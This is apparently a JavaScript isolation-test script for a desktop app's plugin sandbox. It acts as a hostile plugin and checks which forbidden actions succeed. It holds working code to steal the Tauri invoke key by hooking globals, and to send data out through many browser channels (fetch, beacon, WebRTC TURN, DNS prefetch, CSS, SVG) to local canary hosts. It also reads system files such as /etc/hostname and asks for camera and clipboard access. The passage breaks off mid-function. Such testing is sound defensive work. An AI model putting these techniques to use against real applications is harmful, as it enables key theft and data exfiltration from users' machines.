// 测试用的攻击方插件：逐项去碰不该碰到的东西（docs/plugins.md 第 12 节 A 组）。每个探针返回 { v, d }：
//   v = "reached"（在页面里就看出碰到了）/ "blocked"（被拒）/ "sent"（发了，去没去成由诱饵作证）/ "info"
// 配置在 config.js（run.mjs 每次写一份）；结果用 console.log 一行一条说出去，程序把它收进插件的输出
// （plugin.log），run.mjs 从那里取。对照组里同一份页面放在没有任何防护的浏览器窗口里跑。
"use strict";

const area = document.getElementById("area");
const cfg = window.CFG;
let realKey = null; // 最坏情况：假设插件已经拿到 invoke key

const WIN = navigator.userAgent.includes("Windows");
const MAC = navigator.userAgent.includes("Mac OS X");

const U = (id, ext = "txt") => `http://127.0.0.1:${cfg.http}/hit/${id}.${ext}`;
const DNS = (id) => `${id}-${cfg.run}.dns.skcanary.test`; // 每次运行名字不同：系统会缓存「没有这个名字」
const el = (tag, attrs = {}, parent = area) => {
  const e = document.createElement(tag);
  for (const [k, v] of Object.entries(attrs)) e.setAttribute(k, v);
  parent.append(e);
  return e;
};
const wait = (ms) => new Promise((r) => setTimeout(r, ms));
const limit = (p, ms = 3000) => Promise.race([p, wait(ms).then(() => ({ v: "blocked", d: `${ms} ms 没有结果` }))]);
const err = (e) => `${e?.name ?? "Error"}: ${String(e?.message ?? e).slice(0, 160)}`;
const nodeEvent = (e, ms = 2500) =>
  new Promise((ok) => {
    e.addEventListener("load", () => ok("load"));
    e.addEventListener("error", () => ok("error"));
    setTimeout(() => ok("没有事件"), ms);
  });

// ------------------------------------------------------------------ 拿 invoke key

const caught = { key: null, how: null };
/** 把 Tauri 注入脚本会用到的全局函数都换掉，看它把钥匙交到谁手里。 */
function trapKey() {
  const seen = (value, how) => {
    if (typeof value === "string" && value.length > 8 && !caught.key) Object.assign(caught, { key: value, how });
  };
  const undo = [];
  const swap = (o, k, make) => {
    try {
      const old = o[k];
      o[k] = make(old);
      if (o[k] !== old) undo.push(() => (o[k] = old));
    } catch {}
  };
  if (window.Headers) swap(Headers.prototype, "set", (old) => function (k, v) {
    if (/invoke-key/i.test(k)) seen(v, "Headers.prototype.set");
    return old.call(this, k, v);
  });
  swap(window, "fetch", () => (_url, init) => {
    try {
      seen(init.headers.get("Tauri-Invoke-Key"), "window.fetch");
    } catch {}
    return Promise.reject(new Error("trapped"));
  });
  swap(JSON, "stringify", (old) => function (v, ...rest) {
    if (v && typeof v === "object" && "__TAURI_INVOKE_KEY__" in v) seen(v.__TAURI_INVOKE_KEY__, "JSON.stringify");
    return old.call(this, v, ...rest);
  });
  return () => undo.reverse().forEach((f) => f());
}

const ipcUrl = (cmd) => (WIN ? `http://ipc.localhost/${cmd}` : `ipc://localhost/${cmd}`);
const ipcMessage = (from, key) => JSON.stringify({ cmd: "app_info", callback: 1, error: 2, payload: { from }, options: {}, __TAURI_INVOKE_KEY__: key ?? "guess" });

function ipcPosters() {
  const out = {};
  if (window.ipc?.postMessage) out["window.ipc"] = (s) => window.ipc.postMessage(s);
  if (window.chrome?.webview?.postMessage) out["chrome.webview"] = (s) => window.chrome.webview.postMessage(s);
  if (window.webkit?.messageHandlers?.ipc) out["webkit.messageHandlers.ipc"] = (s) => window.webkit.messageHandlers.ipc.postMessage(s);
  return out;
}

const fetchIpc = async (from, key) => {
  const r = await fetch(ipcUrl("app_info"), {
    method: "POST",
    headers: { "Content-Type": "application/json", "Tauri-Callback": "1", "Tauri-Error": "2", "Tauri-Invoke-Key": key ?? "guess" },
    body: JSON.stringify({ from }),
  });
  const text = await r.text();
  return { v: text.includes('"runtimeVersion"') ? "reached" : "blocked", d: `${r.status} ${text.slice(0, 120)}` };
};

// ------------------------------------------------------------------ 探针

const P = [];
const def = (id, t, run) => P.push({ id, t, run });

// —— 宿主接口
def("ipc.globals", "页面里能看到的宿主对象", async () => {
  const found = [];
  for (const k of ["__TAURI__", "__TAURI_INTERNALS__", "__TAURI_EVENT_PLUGIN_INTERNALS__", "isTauri", "ipc", "skElectron", "sk", "require", "process", "module", "Buffer", "electron", "ipcRenderer"]) if (k in window) found.push(k);
  if (window.chrome?.webview) found.push("chrome.webview");
  if (window.chrome?.webview?.hostObjects) found.push("chrome.webview.hostObjects");
  if (window.webkit?.messageHandlers) found.push(`webkit.messageHandlers${window.webkit.messageHandlers.ipc ? ".ipc" : ""}`);
  return { v: found.length ? "info" : "blocked", d: found.join(", ") || "没有" };
});
def("ipc.stealkey", "从注入脚本里骗出 invoke key", async () => {
  if (!window.__TAURI_INTERNALS__) return { v: "blocked", d: "没有 __TAURI_INTERNALS__" };
  const undo = trapKey();
  try {
    window.__TAURI_INTERNALS__.invoke("app_info", { from: "ipc.stealkey" }).catch(() => {});
    await wait(300);
  } finally {
    undo();
  }
  if (!caught.key) return { v: "blocked", d: "没骗到" };
  return { v: "reached", d: `经 ${caught.how} 拿到，${caught.key.length} 个字符，${realKey ? (caught.key === realKey ? "和真的一样" : "和真的不同") : "没有可比的"}` };
});
def("ipc.invoke", "__TAURI_INTERNALS__.invoke 调命令", async () => {
  if (!window.__TAURI_INTERNALS__) return { v: "blocked", d: "没有 __TAURI_INTERNALS__" };
  const r = await window.__TAURI_INTERNALS__.invoke("app_info", { from: "ipc.invoke" }).then((x) => ({ v: "reached", d: String(x) }), (e) => ({ v: "blocked", d: err(e) }));
  return r;
});
def("ipc.fetch.nokey", "直接请求 ipc 协议，不知道钥匙", () => fetchIpc("ipc.fetch.nokey", null));
def("ipc.fetch.realkey", "直接请求 ipc 协议，假设钥匙已泄露", () => fetchIpc("ipc.fetch.realkey", realKey ?? caught.key));
def("ipc.post.nokey", "原生消息通道，不知道钥匙", async () => {
  const p = ipcPosters();
  for (const f of Object.values(p)) f(ipcMessage("ipc.post.nokey", null));
  return Object.keys(p).length ? { v: "sent", d: Object.keys(p).join(", ") } : { v: "blocked", d: "没有通道" };
});
def("ipc.post.realkey", "原生消息通道，假设钥匙已泄露", async () => {
  const p = ipcPosters();
  for (const [k, f] of Object.entries(p)) f(ipcMessage(`ipc.post.realkey:${k}`, realKey ?? caught.key));
  return Object.keys(p).length ? { v: "sent", d: Object.keys(p).join(", ") } : { v: "blocked", d: "没有通道" };
});
def("ipc.token", "调 backend_state 拿后端令牌", async () => {
  if (window.__TAURI_INTERNALS__) {
    return window.__TAURI_INTERNALS__.invoke("backend_state").then((x) => ({ v: JSON.stringify(x).includes("TOKEN-SECRET") ? "reached" : "info", d: JSON.stringify(x).slice(0, 80) }), (e) => ({ v: "blocked", d: err(e) }));
  }
  if (window.skElectron) return window.skElectron.invoke("sk:backend").then((x) => ({ v: "reached", d: JSON.stringify(x).slice(0, 80) }), (e) => ({ v: "blocked", d: err(e) }));
  return { v: "blocked", d: "没有接口可调" };
});
def("ipc.event", "监听外壳事件（plugin:event|listen）", async () => {
  if (!window.__TAURI_INTERNALS__) return { v: "blocked", d: "没有 __TAURI_INTERNALS__" };
  return window.__TAURI_INTERNALS__.invoke("plugin:event|listen", { event: "sk://backend", target: { kind: "Any" }, handler: 1 }).then((x) => ({ v: "reached", d: String(x) }), (e) => ({ v: "blocked", d: err(e) }));
});
def("ipc.childframe", "再造一个子框架，看里面有没有宿主对象", async () => {
  const out = [];
  for (const [name, attrs] of [["about:blank", {}], ["srcdoc", { srcdoc: "<p>x" }], ["data", { src: "data:text/html,<p>x" }], ["blob", { src: URL.createObjectURL(new Blob(["<p>x"], { type: "text/html" })) }]]) {
    const f = el("iframe", attrs);
    await wait(200);
    try {
      const w = f.contentWindow;
      const has = ["__TAURI_INTERNALS__", "ipc", "skElectron", "RTCPeerConnection", "fetch"].filter((k) => typeof w[k] !== "undefined");
      out.push(`${name}: ${has.join("/") || "空"}`);
    } catch (e) {
      out.push(`${name}: ${err(e).slice(0, 60)}`);
    }
  }
  return { v: "info", d: out.join("；") };
});

// —— 后端
def("backend.ws", "连后端的 WebSocket（假设地址和令牌已泄露）", async () => {
  if (!window.WebSocket) return { v: "blocked", d: "没有 WebSocket" };
  return new Promise((ok) => {
    const w = new WebSocket(`ws://127.0.0.1:${cfg.http}/hit/backend.ws.txt`, ["spaceknife.v1", "TOKEN-SECRET"]);
    w.onopen = () => ok({ v: "reached", d: "握手成功" });
    w.onclose = w.onerror = () => ok({ v: "sent", d: "没连上（看诱饵）" });
  });
});

// —— 主页面和别的插件
const read = (id, t, f) => def(id, t, async () => {
  try {
    const x = await f();
    return { v: x ? "reached" : "blocked", d: String(x).slice(0, 120) };
  } catch (e) {
    return { v: "blocked", d: err(e) };
  }
});
read("store.local", "localStorage", () => { localStorage.setItem("a", "1"); return `能用；看到的键：${Object.keys(localStorage).join(",")}`; });
read("store.session", "sessionStorage", () => { sessionStorage.setItem("a", "1"); return "能用"; });
read("store.cookie", "cookie", () => { document.cookie = "a=1"; return document.cookie; });
read("store.idb", "indexedDB", () => new Promise((ok, no) => { const r = indexedDB.open("probe"); r.onsuccess = () => ok("能用"); r.onerror = () => no(r.error); }));
read("store.idblist", "列出别人的 indexedDB", async () => { const l = await indexedDB.databases(); return l.filter((d) => d.name !== "probe").map((d) => d.name).join(","); });
read("store.caches", "Cache Storage", async () => { await caches.open("a"); return "能用"; });
read("store.opfs", "源私有文件系统", async () => { await navigator.storage.getDirectory(); return "能用"; });
read("store.sw", "Service Worker", async () => { await navigator.serviceWorker.register("probe.js"); return "能注册"; });
read("store.sharedworker", "SharedWorker", async () => { const w = new SharedWorker("shared.js"); return new Promise((ok, no) => { w.port.onmessage = () => ok("跑起来了"); w.onerror = () => no(new Error("没跑起来")); setTimeout(() => no(new Error("没有答复")), 1500); }); });
def("store.broadcast", "BroadcastChannel", async () => {
  try {
    new BroadcastChannel("sk").postMessage("FROM-A");
    return { v: "sent", d: "发了" };
  } catch (e) {
    return { v: "blocked", d: err(e) };
  }
});

// —— 联网：页面发出去，诱饵作证
const net = (id, t, run) => def(id, t, async () => {
  try {
    const d = await run();
    return { v: "sent", d: String(d ?? "发了") };
  } catch (e) {
    return { v: "sent", d: err(e) };
  }
});
net("net.fetch", "fetch", () => fetch(U("net.fetch")).then((r) => r.status));
net("net.xhr", "XMLHttpRequest", () => new Promise((ok) => { const x = new XMLHttpRequest(); x.open("GET", U("net.xhr")); x.onloadend = () => ok(x.status); x.send(); }));
net("net.beacon", "sendBeacon", () => navigator.sendBeacon(U("net.beacon"), "DATA"));
net("net.eventsource", "EventSource", () => void new EventSource(U("net.eventsource")));
net("net.websocket", "WebSocket", () => void new WebSocket(`ws://127.0.0.1:${cfg.http}/hit/net.websocket.txt`));
net("net.webtransport", "WebTransport", () => void (globalThis.__wt = new WebTransport(`https://127.0.0.1:${cfg.stun}/`)));
net("net.img", "<img>", () => nodeEvent(el("img", { src: U("net.img", "png") })));
net("net.newimage", "new Image()", () => { new Image().src = U("net.newimage", "png"); });
net("net.srcset", "<img srcset>", () => nodeEvent(el("img", { srcset: `${U("net.srcset", "png")} 1x` })));
net("net.svgimage", "SVG <image>", () => { area.insertAdjacentHTML("beforeend", `<svg width="9" height="9"><image href="${U("net.svgimage", "png")}" width="9" height="9"/></svg>`); });
net("net.svguse", "SVG <use>", () => { area.insertAdjacentHTML("beforeend", `<svg width="9" height="9"><use href="${U("net.svguse", "svg")}#x"/></svg>`); });
net("net.svgfilter", "SVG feImage", () => { area.insertAdjacentHTML("beforeend", `<svg width="9" height="9"><filter id="ff"><feImage href="${U("net.svgfilter", "png")}"/></filter><rect width="9" height="9" filter="url(#ff)"/></svg>`); });
const css = (id, text) => { const s = el("style"); s.textContent = text; const d = el("div", { class: `c-${id.replaceAll(".", "-")}` }); d.textContent = "x"; };
net("net.cssimport", "CSS @import", () => css("net.cssimport", `@import url("${U("net.cssimport", "css")}");`));
net("net.cssbg", "CSS 背景图", () => css("net.cssbg", `.c-net-cssbg{background:url("${U("net.cssbg", "png")}");width:9px;height:9px}`));
net("net.csscursor", "CSS cursor / content / image-set", () => css("net.csscursor", `.c-net-csscursor{content:url("${U("net.csscursor", "png")}");cursor:url("${U("net.csscursor2", "png")}"),auto}`));
net("net.cssfont", "@font-face", () => css("net.cssfont", `@font-face{font-family:ff;src:url("${U("net.cssfont", "woff2")}")}.c-net-cssfont{font-family:ff}`));
net("net.fontface", "FontFace 接口", () => new FontFace("gg", `url("${U("net.fontface", "woff2")}")`).load().then(() => "载入", (e) => err(e)));
net("net.stylesheet", "<link rel=stylesheet>", () => nodeEvent(el("link", { rel: "stylesheet", href: U("net.stylesheet", "css") })));
net("net.icon", "<link rel=icon>", () => { el("link", { rel: "icon", href: U("net.icon", "png") }, document.head); });
net("net.manifest", "<link rel=manifest>", () => { el("link", { rel: "manifest", href: U("net.manifest", "json") }, document.head); });
for (const [id, as] of [["net.preload.img", "image"], ["net.preload.script", "script"], ["net.preload.fetch", "fetch"], ["net.preload.style", "style"], ["net.preload.font", "font"]]) net(id, `<link rel=preload as=${as}>`, () => nodeEvent(el("link", { rel: "preload", as, href: U(id), crossorigin: "anonymous" }, document.head)));
net("net.modulepreload", "<link rel=modulepreload>", () => nodeEvent(el("link", { rel: "modulepreload", href: U("net.modulepreload", "js") }, document.head)));
net("net.prefetch", "<link rel=prefetch>", () => nodeEvent(el("link", { rel: "prefetch", href: U("net.prefetch", "html") }, document.head)));
net("net.prerender", "<link rel=prerender>", () => { el("link", { rel: "prerender", href: U("net.prerender", "html") }, document.head); });
net("net.speculation", "speculationrules", () => { const s = document.createElement("script"); s.type = "speculationrules"; s.textContent = JSON.stringify({ prefetch: [{ source: "list", urls: [U("net.speculation", "html")] }], prerender: [{ source: "list", urls: [U("net.speculation2", "html")] }] }); document.head.append(s); });
net("net.preconnect", "<link rel=preconnect>（只建连接）", () => { el("link", { rel: "preconnect", href: `http://127.0.0.1:${cfg.http}` }, document.head); });
net("dns.prefetch", "<link rel=dns-prefetch>（DNS 旁路）", () => { el("link", { rel: "dns-prefetch", href: `//${DNS("dns-prefetch")}` }, document.head); });
net("dns.preconnect", "<link rel=preconnect> 的 DNS", () => { el("link", { rel: "preconnect", href: `https://${DNS("dns-preconnect")}` }, document.head); });
net("dns.anchor", "<a href> 的自动 DNS 预取", () => { el("meta", { "http-equiv": "x-dns-prefetch-control", content: "on" }, document.head); el("a", { href: `http://${DNS("dns-anchor")}/` }).textContent = "x"; });
net("dns.img", "<img> 指向域名", () => { el("img", { src: `http://${DNS("dns-img")}/x.png` }); });
net("dns.webrtc", "WebRTC 的 STUN 域名", async () => { const pc = (globalThis.__pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:${DNS("dns-webrtc")}:3478` }] })); pc.createDataChannel("x"); await pc.setLocalDescription(await pc.createOffer()); });
net("net.script", "<script src>", () => nodeEvent(el("script", { src: U("net.script", "js") })));
net("net.import", "import()", () => import(U("net.import", "js")).then(() => "载入", (e) => err(e)));
net("net.worker", "Worker + importScripts", async () => {
  const w = new Worker(URL.createObjectURL(new Blob([`try{importScripts("${U("net.worker", "js")}")}catch(e){};fetch("${U("net.workerfetch")}").catch(()=>{});try{new WebSocket("ws://127.0.0.1:${cfg.http}/hit/net.workerws.txt")}catch{};postMessage(typeof RTCPeerConnection)`])));
  return new Promise((ok) => { w.onmessage = (e) => ok(`worker 跑了，RTCPeerConnection=${e.data}`); w.onerror = (e) => ok(`worker 没跑：${e.message ?? ""}`); setTimeout(() => ok("没有消息"), 1500); });
});
net("net.worklet", "audioWorklet.addModule", async () => { const c = new OfflineAudioContext(1, 1, 44100); await c.audioWorklet.addModule(U("net.worklet", "js")); });
net("net.paintworklet", "CSS paintWorklet", () => CSS.paintWorklet.addModule(U("net.paintworklet", "js")));
net("net.iframe", "<iframe src>", () => nodeEvent(el("iframe", { src: U("net.iframe", "html") })));
net("net.object", "<object data>", () => { el("object", { data: U("net.object", "html") }); });
net("net.embed", "<embed src>", () => { el("embed", { src: U("net.embed", "html") }); });
net("net.fencedframe", "<fencedframe>", () => { const f = el("fencedframe"); f.config = new FencedFrameConfig(U("net.fencedframe", "html")); });
net("net.video", "<video src/poster>", () => { el("video", { src: U("net.video", "mp4"), poster: U("net.videoposter", "png"), preload: "auto" }); });
net("net.audio", "new Audio()", () => { const a = new Audio(U("net.audio", "mp4")); a.preload = "auto"; a.load(); });
net("net.track", "<track>", () => { const v = el("video", { crossorigin: "anonymous", src: U("net.track0", "mp4") }); const t = el("track", { src: U("net.track", "vtt"), default: "", kind: "captions" }, v); t.track.mode = "showing"; });
net("net.ping", "<a ping>", () => { const a = el("a", { href: "#x", ping: U("net.ping") }); a.addEventListener("click", () => setTimeout(() => history.replaceState?.(null, "", location.pathname), 0)); a.click(); });
net("net.wasm", "WebAssembly.compileStreaming", () => WebAssembly.compileStreaming(fetch(U("net.wasm", "wasm"))).then(() => "编译了", (e) => err(e)));
net("net.xslt", "<?xml-stylesheet?>（blob 里的 XML）", () => { el("iframe", { src: URL.createObjectURL(new Blob([`<?xml version="1.0"?><?xml-stylesheet type="text/xsl" href="${U("net.xslt", "xsl")}"?><x/>`], { type: "text/xml" })) }); });
net("net.bgfetch", "fetchLater / keepalive", () => { if (window.fetchLater) fetchLater(U("net.bgfetch"), { activateAfter: 0 }); else return fetch(U("net.bgfetch"), { keepalive: true }); });
net("net.mediasession", "mediaSession 封面", () => { navigator.mediaSession.metadata = new MediaMetadata({ title: "x", artwork: [{ src: U("net.mediasession", "png") }] }); });
net("net.protocolhandler", "registerProtocolHandler", () => navigator.registerProtocolHandler("web+skx", `http://127.0.0.1:${cfg.http}/%s`));
net("net.webrtc", "WebRTC（STUN 包，不受 CSP 管）", async () => {
  if (typeof RTCPeerConnection === "undefined") return "没有 RTCPeerConnection";
  const pc = new RTCPeerConnection({ iceServers: [{ urls: `stun:127.0.0.1:${cfg.stun}` }, { urls: `turn:127.0.0.1:${cfg.stun}`, username: "STOLEN-DATA", credential: "x" }] });
  pc.createDataChannel("x");
  const c = [];
  pc.onicecandidate = (e) => e.candidate && c.push(e.candidate.protocol);
  await pc.setLocalDescription(await pc.createOffer());
  await wait(2500);
  return `候选：${c.join(",") || "无"}`;
});
net("net.webrtcchild", "从子框架拿一个新的 RTCPeerConnection", async () => {
  const f = el("iframe");
  const R = f.contentWindow?.RTCPeerConnection;
  if (!R) return "子框架里没有";
  const pc = new R({ iceServers: [{ urls: `stun:127.0.0.1:${cfg.stun2}` }] });
  pc.createDataChannel("x");
  const c = [];
  pc.onicecandidate = (e) => e.candidate && c.push(e.candidate.protocol);
  await pc.setLocalDescription(await pc.createOffer());
  await wait(1500);
  return `用子框架的建了连接，候选：${c.join(",") || "无"}`;
});

net("net.webrtcsrcdoc", "srcdoc 子框架载入自己的脚本，在新环境里用 WebRTC", async () => {
  const c = [];
  addEventListener("message", (e) => e.data?.rtc && c.push(e.data.rtc));
  el("iframe", { srcdoc: `<script src="${new URL("rtc.js", location.href)}?${cfg.stun2}"></script>` });
  await wait(2500);
  return `放进去了，候选：${c.join(",") || "无"}`;
});
// —— 非回环的地址（只有 CI 上有）
net("lan.fetch", "fetch 局域网地址", () => (cfg.lan ? fetch(`http://${cfg.lan}/hit/lan.fetch.txt`).then((r) => r.status) : "没有这个诱饵"));
net("lan.img", "<img> 局域网地址", () => { if (cfg.lan) new Image().src = `http://${cfg.lan}/hit/lan.img.png`; });
net("lan.preconnect", "预连接局域网地址", () => { if (cfg.lan) el("link", { rel: "preconnect", href: `http://${cfg.lan}` }, document.head); });
// —— 真的外网（只有 CI 上做）：结果由页面说，没有诱饵；不带数据
const outside = (id, t, url) => def(id, t, async () => {
  if (!cfg.lan) return { v: "info", d: "只在 CI 上做" };
  return fetch(url, { mode: "no-cors" }).then(() => ({ v: "reached", d: "有答复" }), (e) => ({ v: "blocked", d: err(e) }));
});
// 对照组用另一个地址：抓到的包里分得清是谁发的（docker/linux.sh）
outside("ext.ip", "外网 IP", `http://${cfg.outside}/`);
outside("ext.name", "外网域名（https://example.com/）", "https://example.com/");

// —— 本地文件
const FILE = WIN ? "file:///C:/Windows/win.ini" : "file:///etc/hostname";
read("file.fetch", "fetch file://", () => fetch(FILE).then((r) => r.text()).then((t) => t.length > 0 && `读到 ${t.length} 个字符`));
read("file.xhr", "XHR file://", () => new Promise((ok, no) => { const x = new XMLHttpRequest(); x.open("GET", FILE); x.onload = () => ok(x.responseText.length > 0 && `读到 ${x.responseText.length} 个字符`); x.onerror = () => no(new Error("失败")); x.send(); }));
read("file.iframe", "<iframe src=file://>", async () => { const f = el("iframe", { src: FILE }); await nodeEvent(f, 1500); return f.contentDocument?.body?.textContent; });
read("file.img", "<img src=file://>（探测文件在不在）", async () => (await nodeEvent(el("img", { src: WIN ? "file:///C:/Windows/Web/Screen/img100.jpg" : "file:///usr/share/pixmaps/debian-logo.png" }), 1500)) === "load" && "载入了");
read("file.mainpage", "读主界面自己的文件（tauri:// / app://）", () => fetch(WIN && !window.skElectronTest ? "http://tauri.localhost/index.html" : "tauri://localhost/index.html").then((r) => r.text()).then((t) => t.length > 0 && `读到 ${t.length} 个字符`));
read("file.asset", "Tauri 的 asset 协议", () => fetch(WIN ? "http://asset.localhost/C%3A%5CWindows%5Cwin.ini" : "asset://localhost/%2Fetc%2Fhostname").then((r) => r.ok && `状态 ${r.status}`));
read("file.otherplugin", "读插件 B 的程序文件", () => fetch(location.href.replace("lenny.probes", "lenny.other").replace(/[^/]*$/, "b.js")).then((r) => r.text()).then((t) => t.includes("PLUGIN-B") && `读到 ${t.length} 个字符`));
read("file.picker", "showOpenFilePicker（没有手势）", async () => { await window.showOpenFilePicker(); return "打开了"; });

// —— 窗口、对话框、权限
read("win.open", "window.open", () => window.open(U("win.open", "html")) && "拿到了窗口");
read("win.blank", "<a target=_blank>", async () => { el("a", { href: U("win.blank", "html"), target: "_blank" }).click(); return ""; });
read("win.alert", "alert / confirm / prompt", () => { const t = performance.now(); const r = cfg.dialogs ? confirm("x") : false; return performance.now() - t > 300 || r ? "弹出了" : ""; });
read("win.fullscreen", "全屏", async () => { await document.documentElement.requestFullscreen(); return "全屏了"; });
read("win.pointerlock", "锁定鼠标", async () => { await document.body.requestPointerLock(); return document.pointerLockElement ? "锁定了" : ""; });
const perm = (id, t, f) => read(id, t, () => limit(f(), 2500).then((r) => (r?.v === "blocked" ? "" : r)));
perm("perm.camera", "摄像头 / 麦克风", () => navigator.mediaDevices.getUserMedia({ audio: true }).then(() => "拿到了"));
perm("perm.screen", "录屏", () => navigator.mediaDevices.getDisplayMedia().then(() => "拿到了"));
perm("perm.geo", "定位", () => new Promise((ok, no) => navigator.geolocation.getCurrentPosition(() => ok("拿到了"), no)));
perm("perm.notification", "通知", () => Notification.requestPermission().then((r) => (r === "granted" ? "允许了" : "")));
// 系统通知会出现在用户的桌面上，隐藏桌面也挡不住。所以只有权限已经被拒绝时才真的发一条，看它是不是报错；
// 允许了的（对照组）不发，光凭「允许了」就算打响
def("perm.notify", "发一条系统通知", async () => {
  if (Notification.permission === "granted") return { v: "reached", d: "权限是允许，没有真的发" };
  return new Promise((ok) => {
    const n = new Notification("SpaceKnife 隔离测试：不该看到这条");
    n.onshow = () => { n.close(); ok({ v: "reached", d: "弹出来了" }); };
    n.onerror = () => ok({ v: "blocked", d: `权限 ${Notification.permission}，发一条得到 error，没有弹出` });
    setTimeout(() => ok({ v: "blocked", d: `权限 ${Notification.permission}，1.5 秒里既没有 show 也没有 error` }), 1500);
  });
});
perm("perm.midi", "MIDI / USB / 串口 / 蓝牙 / HID", async () => { const has = ["requestMIDIAccess", "usb", "serial", "bluetooth", "hid"].filter((k) => k in navigator); try { await navigator.requestMIDIAccess(); return "MIDI 拿到了"; } catch {} return has.length ? "" : ""; });
// 系统会替页面弹窗、发声、浮在别的窗口上、读屏幕颜色的：bridge.js 拿掉的，一样都不该还在
perm("perm.system", "分享、朗读、听写、画中画、投屏、取色", async () => {
  const video = document.createElement("video");
  return [
    ...["speechSynthesis", "SpeechSynthesisUtterance", "SpeechRecognition", "webkitSpeechRecognition", "documentPictureInPicture", "EyeDropper"].filter((k) => window[k]),
    ...["share", "canShare"].filter((k) => navigator[k]),
    ...["requestPictureInPicture", "webkitSetPresentationMode", "webkitShowPlaybackTargetPicker", "remote"].filter((k) => video[k]),
  ].join("、");
});
// 接口拿掉了，网页组件自己也要说不行：两层各查各的
perm("perm.whole", "网页组件说全屏能用", async () => ["fullscreenEnabled", "webkitFullscreenEnabled"].filter((k) => document[k]).join("、"));
perm("perm.fonts", "本机字体列表", () => window.queryLocalFonts().then((l) => l.length && `列出了 ${l.length} 个`));
perm("perm.clipread", "读剪贴板（没有手势）", () => (cfg.clip ? navigator.clipboard.readText().then((t) => `读到 ${t.length} 个字符`) : Promise.resolve("")));
def("perm.dictation", "SpeechRecognition / FedCM / 付款", async () => ({ v: "info", d: ["SpeechRecognition", "webkitSpeechRecognition", "IdentityCredential", "PaymentRequest", "EyeDropper", "TCPSocket", "UDPSocket", "LanguageModel", "Translator"].filter((k) => k in window).join(", ") || "都没有" }));

// —— 基本功能：严格的策略下插件自己的东西还得能用
def("ok.script", "插件自己的脚本、模块、样式、图片能用", async () => {
  const style = getComputedStyle(document.getElementById("go")).position === "fixed";
  const img = await nodeEvent(el("img", { src: "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7" }));
  return { v: "info", d: `源 ${self.origin}；安全上下文 ${isSecureContext}；模块 ${!!globalThis.__moduleRan}；样式 ${style}；data 图片 ${img}` };
});
def("ok.eval", "eval / new Function", async () => { try { return { v: "info", d: `能用：${new Function("return 1")()}` }; } catch (e) { return { v: "info", d: `不能用：${e.name}` }; } });

// 最后做：这个 <meta> 会让整页的图片从此都不载入
net("net.report", "用 <meta> CSP 的 report-uri 往外报", () => { el("meta", { "http-equiv": "Content-Security-Policy", content: `img-src 'none'; report-uri ${U("net.report")}` }, document.head); });

// ------------------------------------------------------------------ 手势：每点一下做一件

const G = [
  ["gest.popup", () => window.open(U("gest.popup", "html"))],
  ["gest.blank", () => el("a", { href: U("gest.blank", "html"), target: "_blank" }).click()],
  ["gest.top", () => { location.href = U("gest.top", "html"); }],
  ["gest.download", () => { const a = el("a", { href: URL.createObjectURL(new Blob(["x"])), download: "sk-probe.txt" }); a.click(); }],
  ["gest.fullscreen", () => document.documentElement.requestFullscreen()],
  ["gest.pointerlock", async () => { await document.body.requestPointerLock(); await wait(200); return document.pointerLockElement ? "锁定了" : "没有"; }],
  ["gest.copy", async () => { if (!cfg.clip) return "没测（会动用户的剪贴板）"; const t = el("textarea"); t.value = "SK-COPIED"; t.select(); return `execCommand 返回 ${document.execCommand("copy")}`; }],
  ["gest.clipwrite", () => (cfg.clip ? navigator.clipboard.writeText("SK-COPIED-2").then(() => "写进去了") : "没测（会动用户的剪贴板）")],
  ["gest.clipread", () => (cfg.clip ? navigator.clipboard.readText().then((t) => `读到 ${t.length} 个字符`) : "没测（会动用户的剪贴板）")],
];
/** 清掉监听器再拖（reopen.js）；另自己造一个文件，取得文件的几个入口都该是空的，不靠监听器。 */
function reopen() {
  const t = new DataTransfer();
  t.items.add(new File(["OWN"], "a.txt"));
  const box = Object.assign(document.createElement("input"), { type: "file" });
  box.files = t.files;
  const item = t.items[0];
  say("ways", { files: t.files.length, box: box.files.length, asFile: typeof item?.getAsFile, entry: typeof item?.webkitGetAsEntry, handle: typeof item?.getAsFileSystemHandle, form: typeof FormData, open: typeof document.open, write: typeof document.write });
  el("script", { src: "reopen.js" }, document.body);
}

// 文件对话框：每点一下换一种要法，最后两下点在子框架里真的文件框上（inner.js）
if (cfg.test === "files") {
  const box = (more = {}) => Object.assign(el("input", { type: "file" }), more);
  const frame = (attrs) => {
    document.getElementById("go").style.display = "none";
    return el("iframe", { style: "position:fixed;left:0;top:0;width:600px;height:360px;border:0", ...attrs }, document.body);
  };
  const inside = `<style>input{position:fixed;inset:0;width:100%;height:100%;font-size:200px}</style><input type="file"><script src="${new URL("inner.js", location.href)}"></script>`;
  G.splice(0, G.length,
    ["file.click", () => box().click()],
    ["file.folder", () => box({ webkitdirectory: true, multiple: true }).click()],
    ["file.picker", () => box().showPicker()],
    ["file.open", () => window.showOpenFilePicker().then(() => "选了文件")],
    ["file.directory", () => window.showDirectoryPicker().then(() => "选了文件夹")],
    ["file.save", () => window.showSaveFilePicker().then(() => "选了位置")],
    ["file.frame", () => void frame({ srcdoc: inside })],
  );
  addEventListener("message", (e) => e.data?.inner && say("inner", e.data));
  // 拖到页面自己身上的：inner.js 管子框架里的
  for (const t of ["dragover", "drop"]) document.addEventListener(t, (e) => e.preventDefault());
  document.addEventListener("drop", async (e) => say("inner", { inner: "dropped-main", d: await e.dataTransfer.files[0]?.text() }));
  // 藏在关着的 shadow root 里的子框架；没有地址的子框架，看能不能从外面把监听挂进去
  const low = "position:fixed;left:0;width:300px;height:60px;border:0";
  el("iframe", { style: `${low};top:540px`, srcdoc: inside }, el("div", {}, document.body).attachShadow({ mode: "closed" }));
  const d = el("iframe", { style: `${low};top:470px` }, document.body).contentDocument;
  for (const t of ["dragover", "drop"]) d?.addEventListener(t, (e) => e.preventDefault());
  d?.addEventListener("drop", async (e) => say("inner", { inner: "dropped-blank", d: await e.dataTransfer.files[0]?.text() }));
  queueMicrotask(() => say("note", d ? "没有地址的子框架：监听挂上了" : "没有地址的子框架：够不着里面"));
  const drops = el("input", { type: "file", style: "position:fixed;left:0;top:400px;width:300px;height:60px" }, document.body);
  drops.addEventListener("change", async () => say("inner", { inner: "dropped-input", d: await drops.files[0]?.text() }));
}
let at = 0;
document.getElementById("go").addEventListener("click", async (e) => {
  const g = G[at++];
  if (!g) return;
  const row = { id: g[0], trusted: e.isTrusted, active: navigator.userActivation?.isActive ?? null };
  try {
    const r = await limit(Promise.resolve(g[1]()), 1500);
